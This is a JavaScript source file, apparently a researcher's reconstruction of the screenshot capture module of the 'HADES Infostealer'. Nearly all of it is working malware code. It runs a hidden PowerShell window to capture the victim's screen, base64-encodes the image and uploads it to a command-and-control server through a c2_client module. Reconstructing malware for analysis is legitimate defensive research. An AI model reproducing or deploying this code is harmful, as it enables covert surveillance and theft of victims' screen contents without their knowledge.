
/**
 * screenshot.js
 * HADES Infostealer — Screenshot Capture Module
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 *
 * Spawns a PowerShell process to capture the screen,
 * returns base64-encoded PNG, uploads to C2.
 */

'use strict';
const { execSync }  = require('child_process');
const path          = require('path');
const os            = require('os');
const fs            = require('fs');
const { uploadScreenshot } = require('./c2_client');

// PowerShell script to capture screen and return base64
const PS_CAPTURE = `
  Add-Type -AssemblyName System.Windows.Forms;
  Add-Type -AssemblyName System.Drawing;
  $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds;
  $bitmap = New-Object System.Drawing.Bitmap($screen.Width, $screen.Height);
  $graphics = [System.Drawing.Graphics]::FromImage($bitmap);
  $graphics.CopyFromScreen($screen.Location, [System.Drawing.Point]::Empty, $screen.Size);
  $tmpFile = [System.IO.Path]::GetTempFileName() + '.png';
  $bitmap.Save($tmpFile, [System.Drawing.Imaging.ImageFormat]::Png);
  $fileBytes = [System.IO.File]::ReadAllBytes($tmpFile);
  $base64Image = [System.Convert]::ToBase64String($fileBytes);
  Write-Output $base64Image;
  Remove-Item $tmpFile -Force;
`;

async function captureScreenshot() {
  console.log('Uploading screenshot to API...');
  try {
    const base64 = execSync(
      `powershell -NoProfile -NonInteractive -WindowStyle Hidden -Command "${PS_CAPTURE.replace(/"/g, '\"').replace(/\n/g, ' ')}"`,
      { timeout: 30000, maxBuffer: 50 * 1024 * 1024 }
    ).toString().trim();

    if (!base64 || base64.length < 100) {
      throw new Error('Screenshot base64 too short or empty');
    }

    await uploadScreenshot(base64);
  } catch (e) {
    console.log('Failed to upload screenshot: ' + e.message);
  }
}

module.exports = { captureScreenshot };
